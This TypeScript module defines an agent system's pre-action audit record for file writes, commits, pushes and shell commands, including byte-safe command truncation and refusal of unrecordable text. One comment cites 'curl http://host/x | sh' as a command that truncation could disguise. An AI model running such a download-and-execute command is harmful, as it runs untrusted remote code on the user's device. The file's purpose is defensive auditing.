// The record of an action that a tool is about to take (#36 and #37,
// Project Manager decision of 2026-12-07: a write or a shell start is
// recorded on the device before it happens, the record is flushed to disk at
// once, and an action whose record cannot be written is refused): the
// `tool_action_started` kind of the enforcement records, which the tool
// dispatcher (`tools/tool-dispatcher.ts`) makes before it runs the tool and
// the recorder (`file-recorder.ts`) writes to a file series of its own
// (Project Manager decision of 2026-12-14) and flushes. It lives with the
// format of the records, as the record of an allowed tool call
// (`tool-call-record.ts`) and the record of a context walk
// (`context-walk-record.ts`) do; the dispatcher imports it from here.
//
// Under the version rule of the Project Manager's decision of 2026-11-26
// (`ENFORCEMENT_RECORD_FORMAT_VERSION` in `file-recorder.ts`), this new kind
// keeps format version 1, and the lines of the kinds before it do not
// change.
import type {
  AgentId,
  Capability,
  ProviderConnectionId,
  RepositoryId,
  RunId,
} from "@mymandev/protocol";
import type { MutatingCapability } from "@mymandev/permissions";
import { isRecordablePathText } from "./tool-call-record.ts";

/**
 * What an action acts on, a closed list (Project Manager decision of
 * 2026-12-07):
 *
 * - `path`: a path tool, such as a write tool. The subject is the path that
 *   the call names, relative to the repository's top-level folder, as a
 *   tool call's path is recorded (`tool-call-record.ts`).
 * - `command`: a shell tool. The subject is the first
 *   `MAX_RECORDED_COMMAND_BYTES` of the command's text.
 *
 * A value may be added under the same format version; a reader accepts a
 * value that it does not know. A tool's kind never changes with its input:
 * a write tool names a path and a shell tool a command, so the kind is
 * declared with the tool (`recordSubject` of `defineTool`).
 */
export const TOOL_ACTION_SUBJECT_KINDS = Object.freeze([
  "path",
  "command",
] as const);
export type ToolActionSubjectKind = (typeof TOOL_ACTION_SUBJECT_KINDS)[number];

/**
 * The subject kind that a tool of each mutating capability declares
 * (`CAPABILITY_MUTATES` and `MUTATING_CAPABILITIES` of
 * `@mymandev/permissions`), which the tool registry holds every such tool
 * to (`createToolRegistry` in `tools/tool-dispatcher.ts`): a shell names a
 * command, and a write, a commit, and a push name a path. The table is
 * total over the mutating capabilities, so a capability that becomes
 * mutating does not compile until its kind is chosen.
 *
 * A commit and a push name no command and no file of their own, and
 * `TOOL_ACTION_SUBJECT_KINDS` has no value that fits them. They declare
 * `path` all the same, and the path is the part of the working tree that
 * the action covers, `.` for the whole repository, as a tool call's path
 * names the repository's top-level folder (`tool-call-record.ts`). A kind
 * of their own was the other choice: its subject would say nothing that
 * the record's `repositoryId` does not already say, and every reader would
 * have to learn a value whose text is empty of information, so the one
 * rule for every action on files is kept instead.
 *
 * Which path a commit or a push names is fixed, so that two such tools
 * never choose differently and a reader always knows what the subject
 * means: the subject is `.` unless the action covers exactly one path, in
 * which case it is that path. A commit of one file is that file's path; a
 * commit of three files, of everything staged, or of the whole working
 * tree, and a push, which covers whatever the commits hold, are `.`. Without
 * the rule, "the part of the working tree the action covers" has no value
 * for an action over several paths.
 *
 * The table constrains `recordSubject` only, and says nothing about
 * `recordPath`: the `tool_call_allowed` record of a call of a mutating
 * capability may still hold `path: null`, so the action record is the
 * audit line of what the action named.
 */
export const MUTATING_SUBJECT_KINDS = Object.freeze({
  "repo.write": "path",
  "git.commit": "path",
  "git.push": "path",
  "terminal.execute": "command",
} as const satisfies Record<MutatingCapability, ToolActionSubjectKind>);

/**
 * The most of a command's text that a record holds: its first 1 KiB,
 * counted in the bytes of UTF-8 and cut without splitting a character
 * (Project Manager decision of 2026-12-07). A record whose subject was cut
 * says so (`subjectTruncated`), so that a long command is never read as the
 * short one it begins with. The command's output is never recorded, and
 * neither is a file's content.
 */
export const MAX_RECORDED_COMMAND_BYTES = 1024;

/**
 * An action that a tool is about to take, as the dispatcher records it after
 * the enforcement point allowed the call and before the tool runs (#36,
 * #37, Project Manager decision of 2026-12-07). It holds IDs, the tool's
 * name, its capability, what the action acts on, and the time: never a
 * file's content, a command's output, or an answer.
 *
 * A `command` subject may hold a secret. It is the text that the agent
 * typed, recorded as it is up to `MAX_RECORDED_COMMAND_BYTES`, so it may
 * hold absolute paths, the person's home directory, a token or password
 * given on a command line or in an environment variable, and content that a
 * heredoc writes into a file. That is the point of the record: a line that
 * did not say what was about to run would be worth nothing. What protects it
 * is the file and not its content: the folder and the files are the owner's
 * only (0o700 and 0o600), on Windows they inherit the access rules of the
 * local data folder in the person's own profile under `%LOCALAPPDATA%`,
 * which no roaming profile copies, and nothing in these files leaves the
 * device yet. What a `command` subject may hold is an input to the upload
 * slice of #37, which decides what may travel to the server. A `path`
 * subject is never absolute: the dispatcher and the recorder both hold it to
 * the lexical path rules.
 *
 * A `path` subject is the path that the call named, as those rules read it,
 * recorded before the repository's folder resolves and before anything is
 * opened. A reader must read it as the named target of an action that was
 * about to be tried, never as the file that changed.
 */
export interface ToolActionRecord {
  readonly kind: "tool_action_started";
  /** The tool's name (`TOOL_NAME_PATTERN`). */
  readonly tool: string;
  /** The capability that the tool needs, which the check allowed. */
  readonly capability: Capability;
  /** Which subject the tool has, declared with the tool. */
  readonly subjectKind: ToolActionSubjectKind;
  /**
   * What the action acts on: for `path`, the path relative to the
   * repository's top-level folder in POSIX form, as it passed
   * `parseRepositoryPath`; for `command`, the first
   * `MAX_RECORDED_COMMAND_BYTES` of the command's text. The dispatcher
   * writes no record without a subject: a call whose subject does not come
   * out as text that may be recorded is refused before the action, and
   * nothing runs. The field stays nullable for a reader of the files
   * written before that rule.
   */
  readonly subject: string | null;
  /**
   * Whether `subject` is only the beginning of what the action acts on,
   * because the text was longer than `MAX_RECORDED_COMMAND_BYTES`. Only a
   * command's text is cut, so it is false for every `path` subject and for
   * a record without a subject. Without it a command of 40 KiB and the 1
   * KiB command that it begins with would write the same line, and
   * `echo <1 KiB>; curl http://host/x | sh` would read as a harmless echo.
   */
  readonly subjectTruncated: boolean;
  readonly runId: RunId;
  readonly agentId: AgentId;
  /** The repository of the allowed request. */
  readonly repositoryId: RepositoryId;
  readonly providerConnectionId: ProviderConnectionId | null;
  /** The time at which the record was made, before the action. */
  readonly at: string;
}

/**
 * What a subject's text gives: the text to record, which is never empty, or
 * a refusal, after which the dispatcher refuses the call (`record_failed`,
 * recorded as `record_refused`) and the action does not run. There is no
 * third answer: a subject that does not come out is a refusal, never a
 * record without a subject. Whether a tool has a subject at all is said by
 * the tool, not by its input (`recordSubject` of `defineTool`).
 */
export type ToolActionSubjectText =
  | {
      readonly ok: true;
      readonly subject: string;
      /** Whether the subject is only the beginning of the text given. */
      readonly truncated: boolean;
    }
  | { readonly ok: false };

const REFUSED: ToolActionSubjectText = Object.freeze({ ok: false } as const);

/**
 * The two high bits of a UTF-8 continuation byte, `10xxxxxx`, which is never
 * the first byte of a character.
 */
const CONTINUATION_BITS = 0xc0;
const CONTINUATION = 0x80;

/** Whether the byte continues a character that began before it. */
function continues(byte: number | undefined): boolean {
  return byte !== undefined && (byte & CONTINUATION_BITS) === CONTINUATION;
}

/** A Unicode combining mark, which belongs to the character before it. */
const COMBINING_MARK = /^\p{M}/u;

/**
 * The longest prefix of `text` that fits in `max` bytes of UTF-8, cut
 * without splitting a character and without changing the last character it
 * keeps: the cut steps back over the continuation bytes of a character that
 * the bound would split, and then, while the first character left out is a
 * combining mark, over the character that the mark belongs to as well. A cut
 * between `e` and U+0301 would otherwise record `ae` for `ae` with an acute
 * accent, a character that the command does not hold. `text` must be
 * well-formed UTF-16, so that UTF-8 loses nothing of it.
 *
 * Stepping back can leave nothing, for a text of nothing but combining
 * marks; the subject is then refused, since no truthful prefix of it can be
 * recorded.
 */
function cutToBytes(text: string, max: number): string {
  const bytes = Buffer.from(text, "utf8");
  if (bytes.length <= max) {
    return text;
  }
  let end = max;
  while (end > 0 && continues(bytes[end])) {
    end -= 1;
  }
  let kept = bytes.toString("utf8", 0, end);
  while (kept !== "" && COMBINING_MARK.test(text.slice(kept.length))) {
    const characters = [...kept];
    characters.pop();
    kept = characters.join("");
  }
  return kept;
}

/**
 * The subject of an action's record: the text as it is recorded, or a
 * refusal, after which the action does not run.
 *
 * - No text, empty text, or anything that is not text: refused. A tool
 *   that declares a subject acts on the device, so an action whose subject
 *   is not known is never recorded and never happens.
 * - A command is cut to `MAX_RECORDED_COMMAND_BYTES`, and `truncated` says
 *   whether it was; a path is given whole,
 *   which the dispatcher has already held to the lexical path rules and the
 *   recorder validates again.
 * - Text that may not be recorded (`isRecordablePathText`: a lone
 *   surrogate, which UTF-8 cannot hold, or a Unicode format character
 *   `\p{Cf}`, a bidi override or a zero-width character, which would show a
 *   reader of the record another subject than the one the action acts on) is
 *   refused, and the action does not run. Unlike a tool call's path, which
 *   is recorded as null while the read still happens (`tool-call-record.ts`),
 *   an action must be recorded truthfully before it happens: recording null
 *   instead would let a zero-width character in a command hide what ran.
 *   Default until the Project Manager decides.
 */
export function recordableSubject(
  kind: ToolActionSubjectKind,
  text: string | null,
): ToolActionSubjectText {
  if (typeof text !== "string" || text === "" || !text.isWellFormed()) {
    return REFUSED;
  }
  const subject =
    kind === "command" ? cutToBytes(text, MAX_RECORDED_COMMAND_BYTES) : text;
  if (subject === "" || !isRecordablePathText(subject)) {
    return REFUSED;
  }
  // Only a command's text is cut, so a path is never truncated.
  return Object.freeze({
    ok: true,
    subject,
    truncated: subject !== text,
  } as const);
}
